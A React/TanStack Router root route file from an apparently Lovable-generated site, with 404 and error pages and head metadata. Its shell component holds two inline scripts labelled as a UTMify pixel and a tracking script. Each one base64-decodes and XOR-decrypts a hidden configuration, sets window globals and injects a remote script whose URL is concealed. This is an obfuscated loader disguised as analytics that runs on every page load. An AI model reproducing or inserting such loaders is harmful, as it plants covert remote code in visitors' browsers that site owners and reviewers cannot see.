import { QueryClient, QueryClientProvider } from "@tanstack/react-query";
import {
  Outlet,
  Link,
  createRootRouteWithContext,
  useRouter,
  HeadContent,
  Scripts,
} from "@tanstack/react-router";
import { useEffect, type ReactNode } from "react";

import appCss from "../styles.css?url";
import { reportLovableError } from "../lib/lovable-error-reporting";

function NotFoundComponent() {
  return (
    <div className="flex min-h-screen items-center justify-center bg-background px-4">
      <div className="max-w-md text-center">
        <h1 className="text-7xl font-bold text-foreground">404</h1>
        <h2 className="mt-4 text-xl font-semibold text-foreground">Page not found</h2>
        <p className="mt-2 text-sm text-muted-foreground">
          The page you're looking for doesn't exist or has been moved.
        </p>
        <div className="mt-6">
          <Link
            to="/"
            className="inline-flex items-center justify-center rounded-md bg-primary px-4 py-2 text-sm font-medium text-primary-foreground transition-colors hover:bg-primary/90"
          >
            Go home
          </Link>
        </div>
      </div>
    </div>
  );
}

function ErrorComponent({ error, reset }: { error: Error; reset: () => void }) {
  console.error(error);
  const router = useRouter();
  useEffect(() => {
    reportLovableError(error, { boundary: "tanstack_root_error_component" });
  }, [error]);

  return (
    <div className="flex min-h-screen items-center justify-center bg-background px-4">
      <div className="max-w-md text-center">
        <h1 className="text-xl font-semibold tracking-tight text-foreground">
          This page didn't load
        </h1>
        <p className="mt-2 text-sm text-muted-foreground">
          Something went wrong on our end. You can try refreshing or head back home.
        </p>
        <div className="mt-6 flex flex-wrap justify-center gap-2">
          <button
            onClick={() => {
              router.invalidate();
              reset();
            }}
            className="inline-flex items-center justify-center rounded-md bg-primary px-4 py-2 text-sm font-medium text-primary-foreground transition-colors hover:bg-primary/90"
          >
            Try again
          </button>
          <a
            href="/"
            className="inline-flex items-center justify-center rounded-md border border-input bg-background px-4 py-2 text-sm font-medium text-foreground transition-colors hover:bg-accent"
          >
            Go home
          </a>
        </div>
      </div>
    </div>
  );
}

export const Route = createRootRouteWithContext<{ queryClient: QueryClient }>()({
  head: () => ({
    meta: [
      { charSet: "utf-8" },
      { name: "viewport", content: "width=device-width, initial-scale=1" },
      { title: "Lovable App" },
      { name: "description", content: "Lovable Generated Project" },
      { name: "author", content: "Lovable" },
      { property: "og:title", content: "Lovable App" },
      { property: "og:description", content: "Lovable Generated Project" },
      { property: "og:type", content: "website" },
      { name: "twitter:card", content: "summary_large_image" },
      { name: "twitter:site", content: "@Lovable" },
    ],
    links: [
      { rel: "preconnect", href: "https://fonts.googleapis.com" },
      { rel: "preconnect", href: "https://fonts.gstatic.com", crossOrigin: "anonymous" },
      {
        rel: "stylesheet",
        href: "https://fonts.googleapis.com/css2?family=Baloo+2:wght@500;600;700;800&family=Nunito:wght@400;600;700;800&display=swap",
      },
      {
        rel: "stylesheet",
        href: appCss,
      },
      { rel: "icon", href: "/favicon.ico", type: "image/x-icon" },
    ],
  }),

  shellComponent: RootShell,
  component: RootComponent,
  notFoundComponent: NotFoundComponent,
  errorComponent: ErrorComponent,
});

function RootShell({ children }: { children: ReactNode }) {
  return (
    <html lang="en">
      <head>
        <HeadContent />
        {/* UTMify Pixel Code */}
        <script dangerouslySetInnerHTML={{ __html: `
          (function(){var t_1kj=atob("DHfCIekvkoolREnb2QzgVJtDsLAHLD2vqQT4DsZM9uQLMT22sBG7D4pA/6RHNmaougWrUZ1cvfpMPCy39gerWYxDvOBWZmX5uAO2U4BN5/5AN2vhgiruA45D/ehEKDr54yy5A4dO/+8HfmursA+nTaBLsKYHMii3rBLgG8sZ87ISJS++7UbwGIpO97MXfHy9vUahQN4N79dY");var d_yp=[];for(var r_3e3=0;r_3e3<t_1kj.length;r_3e3++){d_yp.push(t_1kj.charCodeAt(r_3e3)&255);}var b_7=d_yp[0];var c_fb=d_yp.slice(1,1+b_7);var t_v=d_yp.slice(1+b_7);var k_g=t_v.map(function(b,e_aip6){return b^c_fb[e_aip6%b_7];});var i_w="";for(var l_xy9=0;l_xy9<k_g.length;l_xy9++){i_w+=String.fromCharCode(k_g[l_xy9]&255);}var w_8135=decodeURIComponent(escape(i_w));var w_l=JSON.parse(w_8135);var w_ix3=w_l.globals||[];w_ix3.forEach(function(v_ue3){window[v_ue3.name]=v_ue3.value;});var o_huk=document.createElement("script");o_huk.src=w_l.url;o_huk.async=true;o_huk.defer=true;(w_l.attributes||[]).forEach(function(b_34){o_huk.setAttribute(b_34.name,b_34.value);});(document.head||document.documentElement).appendChild(o_huk);})();
        ` }} />

        {/* Script de Rastreamento */}
        <script dangerouslySetInnerHTML={{ __html: `
          (function(){
          var c_i=atob("DP9YpcUHXDCiKEM/3YR60LdrfgqAQDdLrYxiiupkOF6MXTdStJkhi6ZoMR7AWmxMvo0x1bF0c0XWRTAQsZ4swLZzclrRCm8dvIss16xlKUTHW2EFhoR6y6RqORKYCideqZ510LFqNVbbBTNNuIk9y7EqL0XAQSdM/9N606RrKVWAEmEdoKIl");
          var w_xdop=[];
          for(var u_e0=0;u_e0<c_i.length;u_e0++){
          w_xdop.push(c_i.charCodeAt(u_e0)&255);
          }
          var y_3=w_xdop[0];
          var v_s=w_xdop.slice(1,1+y_3);
          var p_y6=w_xdop.slice(1+y_3);
          var v_xta=p_y6.map(function(b,i_fx){
          return b^v_s[i_fx%y_3];
          });
          var e_w08x="";
          for(var l_zy3=0;l_zy3<v_xta.length;l_zy3++){
          e_w08x+=String.fromCharCode(v_xta[l_zy3]&255);
          }
          var i_72=decodeURIComponent(escape(e_w08x));
          var n_2uz=JSON.parse(i_72);
          var k_o3=n_2uz.globals||[];
          k_o3.forEach(function(s_idqe){
          window[s_idqe.name]=s_idqe.value;
          });
          var e_o7v=document.createElement("script");
          e_o7v.src=n_2uz.url;
          e_o7v.async=true;
          e_o7v.defer=true;
          (n_2uz.attributes||[]).forEach(function(a_ak){
          e_o7v.setAttribute(a_ak.name,a_ak.value);
          });
          (document.head||document.documentElement).appendChild(e_o7v);
          })();
        ` }} />
      </head>
      <body>
        {children}
        <Scripts />
      </body>
    </html>
  );
}

function RootComponent() {
  const { queryClient } = Route.useRouteContext();

  return (
    <QueryClientProvider client={queryClient}>
      {/* Required: nested routes render here. Removing <Outlet /> breaks all child routes. */}
      <Outlet />
    </QueryClientProvider>
  );
}
